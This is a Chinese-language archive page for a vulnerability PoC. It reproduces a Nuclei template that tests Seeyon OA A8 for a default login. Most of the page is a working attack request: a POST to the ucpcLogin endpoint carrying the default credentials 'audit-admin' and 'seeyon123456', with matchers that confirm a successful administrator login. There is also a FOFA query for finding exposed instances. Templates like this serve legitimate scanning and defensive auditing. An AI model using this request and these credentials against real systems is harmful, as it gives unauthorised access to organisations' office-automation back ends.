---
title: 'seeyon-a8-default-login: Seeyon OA A8 - Default Login'
cve: ''
severity: 高危
type: ''
vendor: 致远
product: Seeyon OA A8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/seeyon/seeyon-a8-default-login.yaml
biupoc_url: https://poc.biu.life/ti/5T4sgyQOvpSViUp1PdaYuKOMZcMxbeldp1ZnS4hlDP0LUdBewMH1lhdN5VLCdJ_BGvIrvITEBjSF3HgJ60dCT5o2YQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/seeyon/seeyon-a8-default-login.yaml
- https://s4e.io/tools/seeyon-oa-a8-default-login-scanner
- https://blog.csdn.net/qq_33840251/article/details/128773864
- https://www.cnblogs.com/AtesetEnginner/p/12106741.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9C%20OA%20A8%20htmlofficeservlet%20getshell%20%E6%BC%8F%E6%B4%9E/
- https://open.seeyoncloud.com/v5doc/34/35/105/110.html
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
---

# seeyon-a8-default-login: Seeyon OA A8 - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5T4sgyQOvpSViUp1PdaYuKOMZcMxbeldp1ZnS4hlDP0LUdBewMH1lhdN5VLCdJ_BGvIrvITEBjSF3HgJ60dCT5o2YQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Seeyon OA A8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Seeyon (seeyon) OA A8+ Enterprise Edition has a weak password vulnerability, which can be used to log in to the background

## PoC

```yaml
id: seeyon-a8-default-login

info:
  name: Seeyon OA A8 - Default Login
  author: SleepingBag945
  severity: high
  description: |
    Seeyon (seeyon) OA A8+ Enterprise Edition has a weak password vulnerability, which can be used to log in to the background
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="致远互联-OA"
  tags: seeyon,oa,default-login,vuln

http:
  - raw:
      - |
        POST /seeyon/rest/authentication/ucpcLogin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        UserAgentFrom=iphone&login_username={{username}}&login_password={{password}}

    payloads:
      username:
        - 'audit-admin'
      password:
        - 'seeyon123456'
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "\"LoginOK\":\"ok\""
          - "audit-admin"
        condition: and

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 4a0a004730450221009847d64b2f4b4b06583f20ca5b109deae6672bbe152eb3f4a99db610b593fe1a02207474e99708299552959a493008cfba161f22eb7531bb12c9b119e5a5848e1d7a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_seeyon-a8-default-login-seeyon-oa-a8-default-login.yaml`](../../pocs/2025/2025_seeyon-a8-default-login-seeyon-oa-a8-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/seeyon/seeyon-a8-default-login.yaml
- https://s4e.io/tools/seeyon-oa-a8-default-login-scanner
- https://blog.csdn.net/qq_33840251/article/details/128773864
- https://www.cnblogs.com/AtesetEnginner/p/12106741.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9C%20OA%20A8%20htmlofficeservlet%20getshell%20%E6%BC%8F%E6%B4%9E/
- https://open.seeyoncloud.com/v5doc/34/35/105/110.html
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
